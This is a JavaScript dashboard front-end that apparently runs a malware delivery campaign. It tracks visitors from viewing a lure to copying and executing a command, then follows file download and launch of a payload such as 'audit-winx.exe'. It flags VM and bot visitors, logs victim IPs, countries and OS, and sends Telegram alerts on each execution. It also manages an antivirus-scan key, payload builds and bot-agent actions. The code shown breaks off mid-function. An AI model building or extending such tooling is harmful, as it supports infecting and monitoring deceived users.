// @ts-nocheck
let chartInst = null;
let tokensFilled = false;
let chartDays = 14;
let lastChartRaw = null;
let lastChartKey = '';
let lastFunnelData = null;
let lastMetricsData = null;
let notifySettings = {
    notify_chat_id: '',
    notify_execute: 0,
    notify_bot_set: 0,
    notify_bot_mask: '',
    bot_username: '',
    notify_fields: { file: 1, ip: 1, stream: 1, geo: 0, os: 0, result: 1, wait: 0, live: 1, stage_cmd: 1, stage_dl: 1, stage_run: 1 }
};
function defaultNotifyFields() {
    return { file: 1, ip: 1, stream: 1, geo: 0, os: 0, result: 1, wait: 0, live: 1, stage_cmd: 1, stage_dl: 1, stage_run: 1 };
}
function readNotifyFieldsFromUi() {
    const out = defaultNotifyFields();
    document.querySelectorAll('[data-nf]').forEach(el => {
        const k = el.getAttribute('data-nf');
        if (k && Object.prototype.hasOwnProperty.call(out, k))
            out[k] = el.checked ? 1 : 0;
    });
    return out;
}
function applyNotifyFieldsToUi(fields) {
    const f = { ...defaultNotifyFields(), ...(fields || {}) };
    document.querySelectorAll('[data-nf]').forEach(el => {
        const k = el.getAttribute('data-nf');
        if (k && Object.prototype.hasOwnProperty.call(f, k))
            el.checked = !!+f[k];
    });
    updateNotifyPreview();
}
function updateNotifyPreview() {
    const el = document.getElementById('setNotifyPreview');
    if (!el)
        return;
    const f = readNotifyFieldsFromUi();
    const showStages = !!(f.stage_cmd || f.stage_dl || f.stage_run);
    const lines = ['⚡ Execute' + (f.live && showStages ? ' · ⏳' : (f.stage_run ? ' · ✅' : ''))];
    if (f.file)
        lines.push('File: audit-winx.exe');
    if (f.ip)
        lines.push('IP: 127.0.0.1');
    if (f.stream)
        lines.push('Stream: /a094da58aa/api');
    if (f.geo)
        lines.push('Geo: Local, dev');
    if (f.os)
        lines.push('OS: Windows');
    if (showStages) {
        lines.push('');
        lines.push('Status');
        if (f.stage_cmd)
            lines.push('Command: ✅ entered');
        if (f.stage_dl)
            lines.push('File: ' + (f.live ? '⏳ downloading' : '✅ arrived'));
        if (f.stage_run)
            lines.push('Launch: ' + (f.live ? '⏳ waiting' : '✅ launched'));
    }
    el.textContent = lines.join('\n');
}
function switchSettingsTab(name) {
    document.querySelectorAll('.settings-tab').forEach(btn => {
        btn.classList.toggle('active', btn.getAttribute('data-settings-tab') === name);
    });
    document.querySelectorAll('.settings-panel').forEach(panel => {
        panel.classList.toggle('active', panel.getAttribute('data-settings-panel') === name);
    });
}
function bindSettingsTabs() {
    const root = document.getElementById('settingsModal');
    if (!root || root.dataset.tabsBound === '1')
        return;
    root.dataset.tabsBound = '1';
    root.querySelectorAll('.settings-tab').forEach(btn => {
        btn.addEventListener('click', () => switchSettingsTab(btn.getAttribute('data-settings-tab') || 'account'));
    });
    root.querySelectorAll('[data-nf]').forEach(el => {
        el.addEventListener('change', updateNotifyPreview);
    });
}
let _loadInFlight = false;
let _lastOverviewSig = '';
let _statsPainted = false;
let _metricsAnimated = false;
const flowRevealPlugin = {
    id: 'flowReveal',
    beforeDatasetsDraw(chart) {
        const p = chart.$flowProgress;
        if (p == null || p >= 1)
            return;
        const area = chart.chartArea;
        if (!area || area.width <= 0)
            return;
        const { ctx } = chart;
        ctx.save();
        chart.$flowClipActive = true;
        ctx.beginPath();
        ctx.rect(area.left, area.top, area.width * p, area.height);
        ctx.clip();
    },
    afterDatasetsDraw(chart) {
        if (!chart.$flowClipActive)
            return;
        chart.$flowClipActive = false;
        chart.ctx.restore();
    }
};
if (typeof Chart !== 'undefined')
    Chart.register(flowRevealPlugin);
function waitMs(ms) { return new Promise(r => setTimeout(r, ms)); }
function applyFunnelValues() {
    if (!lastFunnelData)
        return;
    const map = { fViews: lastFunnelData.views, fCopies: lastFunnelData.copies, fExec: lastFunnelData.executes };
    Object.entries(map).forEach(([id, val]) => {
        const el = document.getElementById(id);
        if (!el)
            return;
        const ch = el.closest('.story-chapter');
        if (!ch || ch.classList.contains('is-revealed'))
            animateValue(el, val, 750, 'funnel');
        else
            el.textContent = String(val);
    });
}
function applyMetricValues() {
    if (!lastMetricsData)
        return;
    const d = lastMetricsData;
    const ch = document.getElementById('mIPs')?.closest('.story-chapter');
    const revealed = !ch || ch.classList.contains('is-revealed');
    const ips = document.getElementById('mIPs');
    if (ips) {
        if (revealed)
            animateValue(ips, d.ips || 0);
        else
            ips.textContent = String(d.ips || 0);
    }
    const conv = document.getElementById('mConv');
    if (conv)
        conv.textContent = (d.conv || 0) + '%';
    const country = document.getElementById('mCountry');
    const countryHint = document.getElementById('mCountryHint');
    if (country)
        country.textContent = d.country || '—';
    if (countryHint) {
        countryHint.textContent = d.country
            ? t('hint_top_country', { n: d.countryViews || 0 })
            : t('hint_no_geo');
    }
    const streams = document.getElementById('mStreams');
    if (streams) {
        if (revealed)
            animateValue(streams, d.streams || 0);
        else
            streams.textContent = String(d.streams || 0);
    }
    const streamsHint = document.getElementById('mStreamsHint');
    if (streamsHint) {
        streamsHint.textContent = t('hint_streams', { total: d.streamsTotal || 0 });
    }
    const setBar = (id, pct) => {
        const el = document.getElementById(id);
        if (el)
            el.style.setProperty('--w', Math.max(6, Math.min(100, Math.round(+pct || 0))) + '%');
    };
    setBar('mBarIps', 100);
    setBar('mBarConv', Math.min(100, +(d.conv || 0)));
    setBar('mBarCountry', d.country ? 78 : 12);
    const st = Math.max(1, +(d.streamsTotal || 1));
    setBar('mBarStreams', ((+(d.streams || 0) / st) * 100));
}
function chapterAssembleMs(ch) {
    const pieces = ch.querySelectorAll('.assemble-piece').length;
    return Math.min(1600, 400 + pieces * 110);
}
async function revealChapter(ch) {
    if (ch.dataset.revealed === '1')
        return;
    ch.dataset.revealed = '1';
    ch.classList.add('is-visible');
    await waitMs(40);
    ch.classList.add('is-revealed');
    const delay = chapterAssembleMs(ch);
    setTimeout(() => {
        ch.classList.add('is-alive');
        applyFunnelValues();
        applyMetricValues();
        if (window.layoutStoryMarkers)
            window.layoutStoryMarkers();
    }, delay);
    if (ch.querySelector('#chart')) {
        setTimeout(() => {
            if (!chartInst && lastChartRaw)
                renderChart(lastChartRaw, null);
            else if (chartInst && (chartInst.$flowProgress ?? 0) < 1 && !chartBuildRaf) {
                runChartLineBuild(chartInst);
            }
        }, delay + 100);
    }
}
const revealQueue = [];
let revealRunning = false;
async function queueChapterReveal(ch) {
    if (ch.dataset.revealed === '1' || ch.dataset.revealQueued === '1')
        return;
    ch.dataset.revealQueued = '1';
    revealQueue.push(ch);
    if (revealRunning)
        return;
    revealRunning = true;
    while (revealQueue.length)
        await revealChapter(revealQueue.shift());
    revealRunning = false;
}
function getChartDaysFromPeriod() {
    const p = document.getElementById('periodFilter')?.value || '14';
    if (p === 'today')
        return 1;
    if (p === 'all')
        return 30;
    if (p === 'custom') {
        const from = document.getElementById('periodFrom')?.value;
        const to = document.getElementById('periodTo')?.value;
        if (from && to) {
            const diff = Math.ceil((new Date(to + 'T12:00:00') - new Date(from + 'T12:00:00')) / 86400000) + 1;
            return Math.min(Math.max(diff, 1), 90);
        }
        return 14;
    }
    const n = parseInt(p, 10);
    return Number.isFinite(n) && n > 0 ? Math.min(n, 90) : 14;
}
function pulsePanel(card) {
    if (!card || document.documentElement.classList.contains('is-dash-settled'))
        return;
    card.classList.remove('panel-pulse', 'panel-build');
    void card.offsetWidth;
    card.classList.add('panel-pulse', 'panel-build');
}
function isChapterVisible(ch) {
    if (!ch)
        return true;
    const r = ch.getBoundingClientRect();
    return r.top < window.innerHeight * 0.92 && r.bottom > 0;
}
function statsQuery(extra = {}) {
    const p = new URLSearchParams();
    p.set('token', document.getElementById('tokenFilter')?.value || 'all');
    p.set('period', document.getElementById('periodFilter')?.value || '14');
    if (p.get('period') === 'custom') {
        const f = document.getElementById('periodFrom')?.value;
        const t = document.getElementById('periodTo')?.value;
        if (f)
            p.set('from', f);
        if (t)
            p.set('to', t);
    }
    const ev = document.getElementById('feedEvent')?.value;
    const ip = document.getElementById('feedIp')?.value?.trim();
    if (ev)
        p.set('event', ev);
    if (ip)
        p.set('ip', ip);
    Object.entries(extra).forEach(([k, v]) => p.set(k, v));
    return p.toString();
}
function onPeriodChange() {
    const custom = document.getElementById('periodFilter').value === 'custom';
    document.getElementById('periodCustom').classList.toggle('show', custom);
    if (!custom)
        loadData();
}
function exportCsv(type) {
    window.location.href = `${STATS_API}?action=export&type=${type}&${statsQuery()}`;
}
function notifyTokenInputValue() {
    const el = document.getElementById('setNotifyToken');
    if (!el)
        return '';
    const val = String(el.value || '').trim();
    if (!val || el.dataset.masked === '1')
        return '';
    const mask = String(notifySettings.notify_bot_mask || '');
    if (mask && val === mask)
        return '';
    return val;
}
function fillNotifyUi() {
    const chat = document.getElementById('setNotifyChat');
    const exec = document.getElementById('setNotifyExec');
    const token = document.getElementById('setNotifyToken');
    const hint = document.getElementById('setNotifyBotHint');
    const status = document.getElementById('setNotifyStatus');
    const chatId = notifySettings.notify_chat_id && String(notifySettings.notify_chat_id) !== '0'
        ? String(notifySettings.notify_chat_id)
        : '';
    if (chat)
        chat.value = chatId;
    if (exec)
        exec.checked = !!+notifySettings.notify_execute;
    if (token) {
        if (notifySettings.notify_bot_set && notifySettings.notify_bot_mask) {
            token.type = 'text';
            token.value = notifySettings.notify_bot_mask;
            token.dataset.masked = '1';
            token.classList.add('is-masked');
        }
        else {
            token.type = 'password';
            token.value = '';
            delete token.dataset.masked;
            token.classList.remove('is-masked');
        }
    }
    if (hint) {
        if (notifySettings.notify_bot_set) {
            const bot = notifySettings.bot_username ? '@' + notifySettings.bot_username : '';
            hint.textContent = t('notify_bot_set', { mask: notifySettings.notify_bot_mask || '', bot });
        }
        else {
            hint.textContent = t('notify_bot_empty');
        }
    }
    if (status) {
        const bits = [];
        if (notifySettings.notify_bot_set) {
            bits.push(notifySettings.bot_username ? '@' + notifySettings.bot_username : t('notify_bot_ready'));
        }
        else {
            bits.push(t('notify_bot_empty'));
        }
        bits.push(chatId ? ('chat ' + chatId) : t('notify_need_chat'));
        status.textContent = bits.join(' · ');
        status.classList.toggle('is-ok', !!(notifySettings.notify_bot_set && chatId));
    }
    applyNotifyFieldsToUi(notifySettings.notify_fields || defaultNotifyFields());
}
async function refreshNotifySettings() {
    try {
        const res = await fetch(STATS_API + '?action=notify_status', FETCH_OPTS);
        const data = await res.json();
        if (data && data.notify) {
            notifySettings = { ...notifySettings, ...data.notify };
        }
    }
    catch (_) { }
    fillNotifyUi();
}
function bindNotifyTokenField() {
    const token = document.getElementById('setNotifyToken');
    if (!token || token.dataset.bound === '1')
        return;
    token.dataset.bound = '1';
    token.addEventListener('focus', () => {
        if (token.dataset.masked !== '1')
            return;
        token.value = '';
        token.type = 'password';
        delete token.dataset.masked;
        token.classList.remove('is-masked');
    });
}
function openSettings() {
    document.getElementById('setOldPass').value = '';
    document.getElementById('setNewPass').value = '';
    bindSettingsTabs();
    bindNotifyTokenField();
    switchSettingsTab('account');
    fillNotifyUi();
    refreshNotifySettings();
    const atKey = document.getElementById('setAntitotalKey');
    if (atKey)
        atKey.value = '';
    const atHint = document.getElementById('setAntitotalHint');
    if (atHint)
        atHint.textContent = '';
    document.getElementById('settingsMsg').textContent = '';
    document.getElementById('settingsMsg').className = 'modal-msg';
    document.getElementById('settingsModal').classList.remove('hidden');
    if (IS_ADMIN && atHint) {
        fetch(STATS_API + '?action=scan_status', FETCH_OPTS).then(r => r.json()).then(d => {
            if (d.configured)
                atHint.textContent = t('antitotal_configured');
        }).catch(() => { });
    }
    const brHint = document.getElementById('setBuildRootHint');
    const brInput = document.getElementById('setBuildRoot');
    if (brInput)
        brInput.value = '';
    if (IS_ADMIN && brHint) {
        fetch(STATS_API + '?action=build_status', FETCH_OPTS).then(r => r.json()).then(d => {
            if (d.caller_root)
                brHint.textContent = d.caller_root + (d.go_version ? ' · ' + d.go_version : '');
        }).catch(() => { });
    }
    loadPanelDomains();
    loadUserDomains();
    if (IS_ADMIN) {
        const auditIn = document.getElementById('setAuditChat');
        const auditHint = document.getElementById('setAuditChatHint');
        if (auditIn) {
            fetch(STATS_API + '?action=admin_audit_chat', FETCH_OPTS).then(r => r.json()).then(d => {
                auditIn.value = d.chat_id || '';
                if (auditHint) {
                    auditHint.textContent = d.bot_ready ? '' : (t('notify_audit_fail') || '');
                    auditHint.style.color = d.bot_ready ? '' : '#e07070';
                }
            }).catch(() => { });
        }
    }
}
function closeSettings() { document.getElementById('settingsModal').classList.add('hidden'); }
async function saveNotifySettings(extra = {}) {
    const fd = new FormData();
    fd.append('action', 'notify_settings');
    fd.append('notify_chat_id', document.getElementById('setNotifyChat')?.value || '0');
    fd.append('notify_execute', document.getElementById('setNotifyExec')?.checked ? '1' : '');
    const fields = readNotifyFieldsFromUi();
    fd.append('notify_fields', JSON.stringify(fields));
    const tokenVal = notifyTokenInputValue();
    if (tokenVal)
        fd.append('notify_bot_token', tokenVal);
    if (extra.clearBot)
        fd.append('notify_clear_bot', '1');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const raw = await res.text();
    let data = {};
    try {
        data = raw ? JSON.parse(raw) : {};
    }
    catch (_) {
        throw new Error(t('error') + (raw ? '' : ' (empty)'));
    }
    if (!data.ok) {
        const err = data.error === 'bad_token' ? t('notify_bad_token') : (data.error || t('error'));
        throw new Error(err);
    }
    if (data.notify) {
        notifySettings = {
            ...notifySettings,
            ...data.notify,
            notify_fields: { ...defaultNotifyFields(), ...(data.notify.notify_fields || {}) }
        };
        fillNotifyUi();
    }
    return data.notify || notifySettings;
}
async function saveSettings() {
    const msg = document.getElementById('settingsMsg');
    try {
        await saveNotifySettings();
    }
    catch (e) {
        msg.textContent = e.message || t('error');
        msg.className = 'modal-msg err';
        return;
    }
    const oldP = document.getElementById('setOldPass').value;
    const newP = document.getElementById('setNewPass').value;
    if (newP) {
        const fd2 = new FormData();
        fd2.append('action', 'dash_change_password');
        fd2.append('old_password', oldP);
        fd2.append('new_password', newP);
        const res = await fetch(STATS_API, { method: 'POST', body: fd2, ...FETCH_OPTS });
        const data = await res.json();
        if (!data.ok) {
            msg.textContent = t('wrong_old_password');
            msg.className = 'modal-msg err';
            return;
        }
    }
    if (IS_ADMIN) {
        const atKey = document.getElementById('setAntitotalKey')?.value?.trim();
        if (atKey) {
            const fd3 = new FormData();
            fd3.append('action', 'antitotal_key');
            fd3.append('antitotal_api_key', atKey);
            await fetch(STATS_API, { method: 'POST', body: fd3, ...FETCH_OPTS });
            document.getElementById('setAntitotalKey').value = '';
        }
        const brRoot = document.getElementById('setBuildRoot')?.value?.trim();
        if (brRoot) {
            const fd4 = new FormData();
            fd4.append('action', 'build_settings');
            fd4.append('build_caller_root', brRoot);
            await fetch(STATS_API, { method: 'POST', body: fd4, ...FETCH_OPTS });
            document.getElementById('setBuildRoot').value = '';
        }
        const auditChat = document.getElementById('setAuditChat');
        if (auditChat) {
            const fd5 = new FormData();
            fd5.append('action', 'admin_audit_chat_save');
            fd5.append('chat_id', auditChat.value.trim());
            const r5 = await fetch(STATS_API, { method: 'POST', body: fd5, ...FETCH_OPTS });
            const d5 = await r5.json();
            if (d5.error === 'invalid_chat') {
                msg.textContent = t('notify_audit_fail');
                msg.className = 'modal-msg err';
                return;
            }
        }
    }
    msg.textContent = t('saved');
    msg.className = 'modal-msg ok';
    setTimeout(closeSettings, 800);
}
async function testNotify() {
    const msg = document.getElementById('settingsMsg');
    try {
        await saveNotifySettings();
    }
    catch (e) {
        msg.textContent = e.message || t('error');
        msg.className = 'modal-msg err';
        return;
    }
    const fd = new FormData();
    fd.append('action', 'notify_test');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const raw = await res.text();
    let data = {};
    try {
        data = raw ? JSON.parse(raw) : {};
    }
    catch (_) {
        msg.textContent = t('error') + (raw ? '' : ' (empty)');
        msg.className = 'modal-msg err';
        return;
    }
    if (data.ok) {
        msg.textContent = t('notify_test_ok');
        msg.className = 'modal-msg ok';
        return;
    }
    const map = { no_bot: 'notify_need_bot', no_chat: 'notify_need_chat', send_fail: 'notify_send_fail' };
    msg.textContent = t(map[data.error] || 'notify_send_fail');
    msg.className = 'modal-msg err';
}
async function fetchNotifyChat() {
    const msg = document.getElementById('settingsMsg');
    try {
        await saveNotifySettings();
    }
    catch (e) {
        msg.textContent = e.message || t('error');
        msg.className = 'modal-msg err';
        return;
    }
    const fd = new FormData();
    fd.append('action', 'notify_fetch_chat');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok && data.chat_id) {
        const chat = document.getElementById('setNotifyChat');
        if (chat)
            chat.value = String(data.chat_id);
        msg.textContent = t('notify_got_chat', { id: data.chat_id });
        msg.className = 'modal-msg ok';
        return;
    }
    const map = { no_bot: 'notify_need_bot', not_found: 'notify_fetch_fail' };
    msg.textContent = t(map[data.error] || 'notify_fetch_fail');
    msg.className = 'modal-msg err';
}
async function clearNotifyBot() {
    const msg = document.getElementById('settingsMsg');
    try {
        await saveNotifySettings({ clearBot: true });
        msg.textContent = t('saved');
        msg.className = 'modal-msg ok';
    }
    catch (e) {
        msg.textContent = e.message || t('error');
        msg.className = 'modal-msg err';
    }
}
let _ipHistAc = null;
async function showIpHistory(ip) {
    document.getElementById('ipModalTitle').textContent = ip;
    document.getElementById('ipModalBody').innerHTML = '<tr><td colspan="4" class="dash-empty">...</td></tr>';
    document.getElementById('ipModal').classList.remove('hidden');
    if (_ipHistAc)
        _ipHistAc.abort();
    const ac = new AbortController();
    _ipHistAc = ac;
    const timer = setTimeout(() => ac.abort(), 12000);
    try {
        const p = new URLSearchParams();
        p.set('action', 'ip_history');
        p.set('ip', ip);
        const tok = document.getElementById('tokenFilter')?.value;
        if (tok && tok !== 'all')
            p.set('token', tok);
        const res = await fetch(`${STATS_API}?${p}`, { ...FETCH_OPTS, signal: ac.signal });
        const data = await readResJson(res);
        if (_ipHistAc !== ac)
            return;
        document.getElementById('ipModalBody').innerHTML = (data.events || []).length
            ? data.events.map(e => `<tr>
          <td class="td-dim" style="font-size:11px">${(e.created_at || '').slice(0, 16)}</td>
          <td>${evTag(e.event, e.is_vm, e.is_bot)}</td>
          <td>${escHtml(e.label || e.stream_path || e.token?.slice(0, 12) || '—')}</td>
          <td class="td-dim">${escHtml(e.city || e.country || '—')}</td>
        </tr>`).join('')
            : '<tr><td colspan="4" class="dash-empty">' + escHtml(t('no_events')) + '</td></tr>';
    }
    catch (e) {
        if (ac.signal.aborted && _ipHistAc !== ac)
            return;
        document.getElementById('ipModalBody').innerHTML =
            '<tr><td colspan="4" class="dash-empty">' + escHtml(t('error_load') || t('error') || 'error') + '</td></tr>';
    }
    finally {
        clearTimeout(timer);
    }
}
function closeIpModal() { document.getElementById('ipModal').classList.add('hidden'); }
// @ts-nocheck
function escHtml(s) {
    return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}
function btnDelIcon() {
    return '<svg viewBox="0 0 12 12" aria-hidden="true"><path d="M3 3l6 6M9 3L3 9" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"/></svg>';
}
// ─── UTILS ───────────────────────────────────────────────────────────────────
function flagImg(code) {
    if (!code || String(code).length !== 2)
        return '';
    const cc = encodeURIComponent(String(code).toLowerCase());
    return `<span class="flag-wrap"><img class="flag" src="https://flagcdn.com/${cc}.svg" width="22" height="16" alt="" loading="lazy" decoding="async" draggable="false"></span>`;
}
function timeAgo(dt) {
    if (!dt)
        return '—';
    const diff = Math.floor((Date.now() - new Date(dt.replace(' ', 'T') + 'Z')) / 1000);
    if (diff < 60)
        return t('time_s', { n: diff });
    if (diff < 3600)
        return t('time_m', { n: Math.floor(diff / 60) });
    if (diff < 86400)
        return t('time_h', { n: Math.floor(diff / 3600) });
    return t('time_d', { n: Math.floor(diff / 86400) });
}
function dashMarkBackend(down) {
    let bar = document.getElementById('dashBackendDown');
    if (!down) {
        if (bar)
            bar.hidden = true;
        return;
    }
    if (!bar) {
        bar = document.createElement('div');
        bar.id = 'dashBackendDown';
        bar.className = 'dash-backend-down';
        const host = document.querySelector('.shell-top') || document.body;
        host.prepend(bar);
    }
    bar.hidden = false;
    bar.textContent = window.LANG === 'en'
        ? 'Backend is down. Showing the last data.'
        : 'Бэкенд недоступен. На экране последние данные.';
}
function dashApiCacheKey(url) {
    return 'cfmd:' + String(url).split('#')[0];
}
(function () {
    const raw = window.fetch.bind(window);
    window.fetch = function (input, init) {
        const method = String((init && init.method) || (input && input.method) || 'GET').toUpperCase();
        const url = typeof input === 'string' ? input : ((input && input.url) || '');
        const dashGet = method === 'GET'
            && !!window.STATS_API
            && url.indexOf(window.STATS_API) === 0
            && !/[?&]action=(export|bot_agent_download|bot_rd_frame)(?:&|$)/.test(url);
        return raw(input, init).then((res) => {
            if (!dashGet)
                return res;
            if (res.ok) {
                res.clone().text().then((text) => {
                    if (!text || text.length > 400000 || text.charAt(0) !== '{')
                        return;
                    try {
                        localStorage.setItem(dashApiCacheKey(url), text);
                    }
                    catch (e) { }
                }).catch(() => { });
                dashMarkBackend(false);
                return res;
            }
            if (res.status < 500)
                return res;
            let cached = '';
            try {
                cached = localStorage.getItem(dashApiCacheKey(url)) || '';
            }
            catch (e) { }
            if (!cached) {
                dashMarkBackend(true);
                return res;
            }
            dashMarkBackend(true);
            return new Response(cached, { status: 200, headers: { 'Content-Type': 'application/json' } });
        }).catch((err) => {
            if (!dashGet)
                throw err;
            let cached = '';
            try {
                cached = localStorage.getItem(dashApiCacheKey(url)) || '';
            }
            catch (e) { }
            dashMarkBackend(true);
            if (!cached)
                throw err;
            return new Response(cached, { status: 200, headers: { 'Content-Type': 'application/json' } });
        });
    };
})();
function dashLabel(key, vars) {
    const s = t(key, vars);
    return s && s !== key ? s : (s || key);
}
function dashApplyChrome() {
    if (!document.body)
        return;
    document.documentElement.lang = window.LANG || 'ru';
    document.querySelectorAll('[data-i18n]').forEach((el) => {
        const vars = {};
        const total = el.getAttribute('data-i18n-var-total');
        if (total !== null)
            vars.total = total;
        el.textContent = dashLabel(el.getAttribute('data-i18n'), Object.keys(vars).length ? vars : undefined);
    });
    document.querySelectorAll('[data-i18n-placeholder],[data-i18n-title],[data-i18n-aria-label],[data-i18n-label-on],[data-i18n-label-off]').forEach((el) => {
        ['placeholder', 'title', 'aria-label'].forEach((name) => {
            const key = el.getAttribute('data-i18n-' + name);
            if (key)
                el.setAttribute(name, dashLabel(key));
        });
        const on = el.getAttribute('data-i18n-label-on');
        const off = el.getAttribute('data-i18n-label-off');
        if (on)
            el.setAttribute('data-label-on', dashLabel(on));
        if (off)
            el.setAttribute('data-label-off', dashLabel(off));
    });
    document.querySelectorAll('[data-user="name"]').forEach((el) => { el.textContent = window.DASH_USER || ''; });
    document.querySelectorAll('[data-user-value="tg"]').forEach((el) => { el.value = String(window.MY_TG_ID || ''); });
    document.querySelectorAll('[data-boot="csrf"]').forEach((el) => {
        if (el.tagName === 'META')
            el.setAttribute('content', window.DASH_CSRF || '');
        else
            el.value = window.DASH_CSRF || '';
    });
    document.querySelectorAll('[data-boot="works-gear"]').forEach((el) => {
        el.textContent = (window.DASH_TAB_WORKS_I18N && window.DASH_TAB_WORKS_I18N.gear) || dashLabel('tab_works_gear');
    });
    document.querySelectorAll('[data-nav="logout"]').forEach((el) => {
        const base = window.DASH_BASE || '/dashboard';
        el.setAttribute('href', base + (base.indexOf('?') >= 0 ? '&' : '?') + 'logout=1');
    });
    document.querySelectorAll('[data-lang]').forEach((el) => {
        const lang = el.getAttribute('data-lang');
        el.classList.toggle('active', lang === window.LANG);
        const base = window.DASH_BASE || '/dashboard';
        el.setAttribute('href', base + (base.indexOf('?') >= 0 ? '&' : '?') + 'lang=' + lang);
    });
}
dashApplyChrome();
if (window.DASH_DB_DOWN)
    dashMarkBackend(true);
function evTag(ev, isVm, isBot, reason) {
    const map = {
        view: ['tag-view', 'view'],
        copy: ['tag-copy', 'copy'],
        execute: ['tag-execute', 'exec'],
        download: ['tag-download', 'dl'],
        launch_ok: ['tag-run', 'start'],
        launch_fail: ['tag-runfail', 'fail'],
        vm: ['tag-view', 'vm'],
    };
    const [cls, lbl] = map[ev] || ['tag-view', ev];
    let label = lbl;
    if (ev === 'launch_fail' && reason)
        label = 'fail:' + reason;
    const extra = [];
    if (+isVm === 1)
        extra.push('<span class="tag tag-vm" title="VM">VM</span>');
    if (+isBot === 1)
        extra.push('<span class="tag tag-bot" title="bot">bot</span>');
    return `<span class="tag ${cls}">${label}</span>` + (extra.length ? ' ' + extra.join('') : '');
}
// @ts-nocheck
async function loadData(opts = {}) {
    if (_loadInFlight)
        return;
    if (typeof dashTabIsWorks === 'function' && dashTabIsWorks('stats'))
        return;
    if (!opts.force && document.hidden)
        return;
    if (!opts.force && !document.getElementById('tab-stats')?.classList.contains('active'))
        return;
    _loadInFlight = true;
    try {
        const extra = opts.fresh ? { fresh: '1' } : {};
        const res = await fetch(`${STATS_API}?${statsQuery(extra)}`, FETCH_OPTS);
        const data = await res.json();
        if (data.db_error) {
            console.error('stats db_error', data.db_error);
            const errEl = document.getElementById('lastUpd');
            if (errEl)
                errEl.textContent = 'DB: ' + data.db_error;
        }
        const sig = JSON.stringify({
            t: data.totals,
            u: data.unique_ips,
            f: data.funnel,
            del: data.delivery,
            c: data.chart_data,
            co: data.top_countries,
            d: data.top_domains,
            o: data.top_os,
            i: data.top_ips,
            r: data.recent && data.recent[0] ? (data.recent[0].id || data.recent[0].created_at) : 0,
            rf: [document.getElementById('feedEvent')?.value || '', document.getElementById('feedIp')?.value || '', (data.recent || []).length],
            k: data.tokens_list,
        });
        if (sig !== _lastOverviewSig) {
            _lastOverviewSig = sig;
            renderMetrics(data);
            renderFunnel(data.funnel);
            renderDeliveryRing(data.delivery);
            renderChart(data.chart_data, data.period);
            renderCountries(data.top_countries);
            renderDomains(data.top_domains || []);
            renderOs(data.top_os || []);
            renderIPs(data.top_ips);
            renderTokens(data.tokens_list || []);
            fillTokenFilter(data.tokens_list || []);
            refreshCustomSelect(document.getElementById('tokenFilter'));
            refreshCustomSelect(document.getElementById('periodFilter'));
            refreshCustomSelect(document.getElementById('feedEvent'));
            syncStatsResetTokenBtn();
            _statsPainted = true;
            _metricsAnimated = true;
            document.documentElement.classList.add('is-dash-settled');
        }
        renderFeed(data.recent || []);
        if (data.notify) {
            notifySettings = {
                ...notifySettings,
                ...data.notify,
                notify_fields: { ...defaultNotifyFields(), ...(data.notify.notify_fields || {}) }
            };
        }
        const el = document.getElementById('lastUpd');
        if (el) {
            const d = new Date();
            el.textContent = d.toLocaleTimeString(LANG === 'en' ? 'en-US' : 'ru-RU', { hour: '2-digit', minute: '2-digit' });
        }
    }
    catch (e) {
        console.error(e);
    }
    _loadInFlight = false;
}
function renderFunnel(f) {
    if (!f)
        return;
    lastFunnelData = { views: f.views || 0, copies: f.copies || 0, executes: f.executes || 0 };
    applyFunnelValues();
    document.getElementById('fCopyPct').textContent = t('funnel_copy_pct', { pct: f.conv_copy });
    document.getElementById('fExecPct').textContent = t('funnel_exec_pct', { exec: f.conv_exec, chain: f.conv_chain });
    const botsEl = document.getElementById('fExecBots');
    const botsN = +f.bots || +f.vms || 0;
    if (botsEl) {
        if (botsN > 0) {
            botsEl.hidden = false;
            botsEl.textContent = t('funnel_bots_note', { n: botsN });
        }
        else {
            botsEl.hidden = true;
            botsEl.textContent = '';
        }
    }
    const max = Math.max(+f.views, +f.copies, +f.executes, 1);
    const setBar = (id, val) => {
        const el = document.getElementById(id);
        if (el)
            el.style.width = Math.max(4, Math.round((+val / max) * 100)) + '%';
    };
    setBar('fBarViews', f.views);
    setBar('fBarCopies', f.copies);
    setBar('fBarExec', f.executes);
    const steps = document.querySelectorAll('#funnelBox .funnel-step');
    steps.forEach(s => s.classList.remove('is-active'));
    if (+f.executes > 0)
        steps[2]?.classList.add('is-active');
    else if (+f.copies > 0)
        steps[1]?.classList.add('is-active');
    else if (+f.views > 0)
        steps[0]?.classList.add('is-active');
}
function dt(key, fallback) {
    const s = t(key);
    return (!s || s === key) ? fallback : s;
}
function renderDeliveryRing(d) {
    const box = document.getElementById('deliveryRing');
    const bar = document.getElementById('deliveryBar');
    const legend = document.getElementById('deliveryLegend');
    const pctEl = document.getElementById('deliveryPct');
    const donut = document.getElementById('deliveryDonut');
    if (!box || !legend || !pctEl)
        return;
    d = d || {};
    const exec = Math.max(0, +d.executes || 0);
    const dl = Math.max(0, +d.downloads || 0);
    const run = Math.max(0, +d.run || 0);
    const fail_dl = Math.max(0, +d.fail_download || 0);
    const fail_run = Math.max(0, +d.fail_run || 0);
    const fail_msi = Math.max(0, +d.fail_msi || 0);
    const fail_other = Math.max(0, +d.fail_other || 0);
    const funnel = [
        { n: exec, color: '#8ab4f8', label: dt('delivery_exec', 'Script') },
        { n: dl, color: '#7dd3a0', label: dt('delivery_file', 'File') },
    ];
    const pie = [
        { n: run, color: '#e4c070', label: dt('delivery_run', 'Start') },
        { n: fail_dl, color: '#e07070', label: dt('delivery_fail_dl', 'Fail: DL') },
        { n: fail_run, color: '#e09a4a', label: dt('delivery_fail_run', 'Fail: Run') },
        { n: fail_msi, color: '#c07ae0', label: dt('delivery_fail_msi', 'Fail: MSI') },
        { n: fail_other, color: '#8a8494', label: dt('delivery_fail_other', 'Fail: Other') },
    ];
    const slices = pie.filter(s => s.n > 0);
    const total = slices.reduce((a, s) => a + s.n, 0);
    const rate = dl > 0 ? Math.min(100, Math.round((run / dl) * 100)) : 0;
    pctEl.textContent = total ? (rate + '%') : '—';
    if (bar) {
        bar.hidden = true;
        bar.innerHTML = '';
    }
    if (donut) {
        const dpr = window.devicePixelRatio || 1;
        const size = 120;
        donut.width = size * dpr;
        donut.height = size * dpr;
